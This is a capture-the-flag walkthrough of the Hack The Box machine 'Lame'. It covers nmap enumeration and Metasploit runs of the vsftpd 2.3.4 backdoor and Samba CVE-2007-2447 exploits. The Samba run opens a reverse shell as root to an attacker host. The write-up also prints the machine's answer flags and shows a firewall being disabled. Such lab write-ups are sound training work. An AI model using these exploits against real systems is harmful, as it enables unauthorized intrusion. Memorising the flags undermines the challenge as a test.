>[!tldr] Lame is an easy Linux machine, requiring only one exploit to obtain root access. It was the first machine published on Hack The Box and was often the first machine for new users prior to its retirement.

# Guided Mode
## Task 1. `How many of the nmap top 1000 TCP ports are open on the remote host?`
1. To find the top 1000 i used `--top-ports=1000`
```shell
❯ nmap 10.129.110.64 --top-ports=1000 -Pn
<SNIP>
Not shown: 996 filtered tcp ports (no-response)
PORT    STATE SERVICE
21/tcp  open  ftp
22/tcp  open  ssh
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds

Nmap done: 1 IP address (1 host up) scanned in 5.59 seconds
```
- **Task 1:** `4`
## Task 2. `What version of VSFTPd is running on Lame?`
1. I used nmap to scan port 21 with `-sV` which scans versions
```shell
❯ nmap 10.129.110.64 -p21 -sV -Pn
<SNIP>
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
Service Info: OS: Unix
```
- **Task 2:** `2.3.4`

## Task 3. `There is a famous backdoor in VSFTPd version 2.3.4, and a Metasploit module to exploit it. Does that exploit work here?`
1. First I had to find the exploit with `msfconsole`
```shell
msf > search vsftpd
a
Matching Modules
================

   #  Full Name                             Disclosure Date  Rank       Check  Name
   -  ---------                             ---------------  ----       -----  ----
   0  auxiliary/dos/ftp/vsftpd_232          2011-02-03       normal     Yes    VSFTPD 2.3.2 and Earlier STAT Denial of Service
   1  exploit/unix/ftp/vsftpd_234_backdoor  2011-07-03       excellent  Yes    VSFTPD 2.3.4 Backdoor Command Execution
   2    \_ target: Linux/Unix Command       .                .          .      .
   3    \_ target: Backdoor Command Shell   .                .          .      .


Interact with a module by name or index. For example info 3, use 3 or use exploit/unix/ftp/vsftpd_234_backdoor
After interacting with a module you can manually set a TARGET with set TARGET 'Backdoor Command Shell'

msf > use 1
[*] Using configured payload cmd/linux/http/x86/meterpreter_reverse_tcp
msf exploit(unix/ftp/vsftpd_234_backdoor) >
```

2. Next, I had to set the options and try the backdoor to verify it works
```shell
msf exploit(unix/ftp/vsftpd_234_backdoor) > exploit
[*] Started reverse TCP handler on 10.10.14.108:4444
[*] 10.129.110.64:21 - Running automatic check ("set AutoCheck false" to disable)
[*] 10.129.110.64:21 - FTP banner hints its vulnerable: 220 (vsFTPd 2.3.4)
[+] 10.129.110.64:21 - The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
[!] 10.129.110.64:21 - Unable to connect to backdoor on 6200/TCP. Cooldown?
[*] Exploit completed, but no session was created.
```
- **Task 3:** `no`

## Task 4. `What version of Samba is running on Lame? Give the numbers up to but not including "-Debian".`
1. Samba is ran on ports `139,445` so i scanned those ports with `nmap -sV`
```shell
❯ nmap 10.129.110.64 -p139,445 -sV -Pn
<SNIP>
PORT    STATE SERVICE     VERSION
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```
- *No exact version*

2. Instead, I tried `-sC` to use scripts to find the version
```shell
❯ nmap 10.129.110.64 -p139,445 -sC -Pn
<SNIP>
PORT    STATE SERVICE
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds

Host script results:
|_clock-skew: mean: 2h30m35s, deviation: 3h32m08s, median: 34s
| smb-os-discovery:
|   OS: Unix (Samba 3.0.20-Debian)
|   Computer name: lame
|   NetBIOS computer name:
|   Domain name: hackthebox.gr
|   FQDN: lame.hackthebox.gr
|_  System time: 2026-12-03T12:08:30-05:00
|_smb2-time: Protocol negotiation failed (SMB2)
| smb-security-mode:
|   account_used: <blank>
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
```
- **Task 4:** `3.0.20`

## Task 5. `What 2007 CVE allows for remote code execution in this version of Samba via shell metacharacters involving the SamrChangePassword function when the "username map script" option is enabled in smb.conf?`
1. First I opened up `msfconsole` to search for exploits
```shell
msf > search samba 3.0.20

Matching Modules
================

   #  Full Name                           Disclosure Date  Rank       Check  Name
   -  ---------                           ---------------  ----       -----  ----
   0  exploit/multi/samba/usermap_script  2007-05-14       excellent  No     Samba "username map script" Command Execution
```
- Inside the module I used `show info` which had hyperlinks and one was [National Vulnerability Database](https://nvd.nist.gov/vuln/detail/cve-2007-2447)
- **Task 5:** `CVE-2007-2447`

## Task 6. `Exploiting CVE-2007-2447 returns a shell as which user?`
1. After setting up the options `msfconsole` returns a **root** user
```shell
msf exploit(multi/samba/usermap_script) > run
[*] Started reverse TCP handler on 10.10.14.108:4444
[*] Command shell session 1 opened (10.10.14.108:4444 -> 10.129.110.64:39269) at 2026-12-03 12:29:57 -0500

whoami
root
```
- **Task 6:** `root`

## User Flag
1. After some enumeration I found the user flag 
```shell
root@lame:/# cat home/makis/user.txt
cat home/makis/user.txt
7230ee926f0b6e8805347a3297c7f000
``` 
- **User Flag:** `7230ee926f0b6e8805347a3297c7f000`

## Root Flag
1. After some enumeration I found the root flag 
```shell
root@lame:/# cat root/root.txt
cat root/root.txt
bc253af69ee5fee40fcadf2d4c6efa81
```
- **Root Flag:** `bc253af69ee5fee40fcadf2d4c6efa81`

## Task 9. `With a root shell, we can look at why the VSFTPd exploit failed. Our initial nmap scan showed four open TCP ports. Running netstat -tnlp shows many more ports listening, including ones on 0.0.0.0 and the boxes external IP, so they should be accessible. What must be blocking connection to these ports?`
1. First I checked `ufw status` but which was activated
- **Task 9:** `firewall`

## Task 10. `When the VSFTPd backdoor is trigger, what port starts listening?`
1. First I had to disable the firewall
	1. `ufw disable`
2. Next, I checked the ports `netstat -tnlp`
3. Then i started the `msfconsole` samba exploit
4. Lastly, I ran `netstat -tnlp` again to see what port opened and it was
```shell
tcp        0      0 0.0.0.0:6200            0.0.0.0:*               LISTEN      6133/qSKKYhjVBZIn
```
- **Task 10:** `6200`

## Task 11. `When the VSFTPd backdoor is triggered, does port 6200 start listening on Lame?`
1. This was answered in our previous question!
- **Task 11:** `yes`

